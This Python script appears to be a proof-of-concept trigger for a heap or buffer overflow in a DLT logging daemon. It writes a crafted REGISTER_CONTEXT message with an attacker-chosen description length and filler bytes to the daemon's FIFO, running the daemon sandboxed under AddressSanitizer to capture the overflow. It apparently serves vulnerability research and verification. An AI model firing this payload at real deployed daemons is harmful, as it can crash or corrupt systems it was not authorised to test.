#!/usr/bin/env python3
"""Throwaway: send a crafted DLTv2 REGISTER_CONTEXT (message 4) DUH message
to the real daemon's local FIFO and capture the result. Same sink as the
REGISTER_APPLICATION lane but the second vulnerable copy site."""
import argparse, hashlib, os
from pathlib import Path
import signal, struct, subprocess, time

ap = argparse.ArgumentParser()
ap.add_argument("binary")
ap.add_argument("name")
ap.add_argument("--length", type=int, default=512)
ap.add_argument("--port", type=int, default=18445)
args = ap.parse_args()

root = Path(__file__).resolve().parent
run = root / "run"
evidence = root / "evidence"
case = run / args.name
for d in (run, evidence, case):
    d.mkdir(exist_ok=True)
for stale in (case / "dlt", run / "dlt-ctrl.sock"):
    try: stale.unlink()
    except FileNotFoundError: pass

apid, ctid = b"TAUF", b"CTX1"
# DltUserHeader(8) + V2 REGISTER_CONTEXT body:
# apidlen:u8 apid ctidlen:u8 ctid log_level_pos:i32 log_level:i8
# trace_status:i8 pid:i32 description_length:u32 description
header = b"DUH\x01" + struct.pack("=I", 4)
body = (bytes([len(apid)]) + apid + bytes([len(ctid)]) + ctid +
        struct.pack("=i", 0) + bytes([0, 0]) + struct.pack("=i", 1337) +
        struct.pack("=I", args.length))
desc = b"\x41" * min(args.length, 256) + b"\x44" * max(0, args.length - 256)
payload = header + body + desc
payload_path = evidence / (args.name + ".bin")
payload_path.write_bytes(payload)
print("CTX_PAYLOAD bytes=%d desc_len=%d desc_sha256=%s" %
      (len(payload), args.length, hashlib.sha256(desc).hexdigest()))
print("CTX_HEAD", payload[:30].hex())

binary = Path(args.binary).resolve()
log = evidence / (args.name + ".out")
inner = [str(binary), "-c", str(root / "dlt.conf"), "-t", str(case),
         "-x", "2", "-p", str(args.port)]
cmd = ["bwrap", "--die-with-parent", "--ro-bind", "/", "/",
       "--dev-bind", "/dev", "/dev", "--proc", "/proc", "--tmpfs", "/tmp",
       "--bind", str(run), str(run), "--"] + inner
env = dict(os.environ, ASAN_OPTIONS="detect_leaks=0:abort_on_error=1:symbolize=1")
with log.open("wb") as fh:
    proc = subprocess.Popen(cmd, cwd=root, stdout=fh, stderr=subprocess.STDOUT,
                            env=env, start_new_session=True)
    ready = False
    deadline = time.monotonic() + 5
    while time.monotonic() < deadline:
        if "Listening on ip 127.0.0.1" in log.read_text(errors="replace"):
            ready = True; break
        if proc.poll() is not None: break
        time.sleep(0.05)
    print("CTX_CASE ready=%s pre_rc=%s" % (ready, proc.poll()))
    if ready:
        fd = os.open(str(case / "dlt"), os.O_WRONLY)
        try: sent = os.write(fd, payload)
        finally: os.close(fd)
        print("CTX_WIRE_SENT", sent)
    try: proc.wait(timeout=1.5)
    except subprocess.TimeoutExpired:
        os.killpg(proc.pid, signal.SIGKILL); proc.wait(timeout=3)
    print("CTX_CASE rc=", proc.returncode)

text = log.read_text(errors="replace")
for line in text.splitlines():
    if any(t in line for t in ("Listening on ip", "AddressSanitizer", "WRITE of size",
                               "SUMMARY:", "register_context", "registered for PID",
                               "exceeds limit", "Unable to get", "#0 ", "#1 ", "#2 ")):
        print(line)
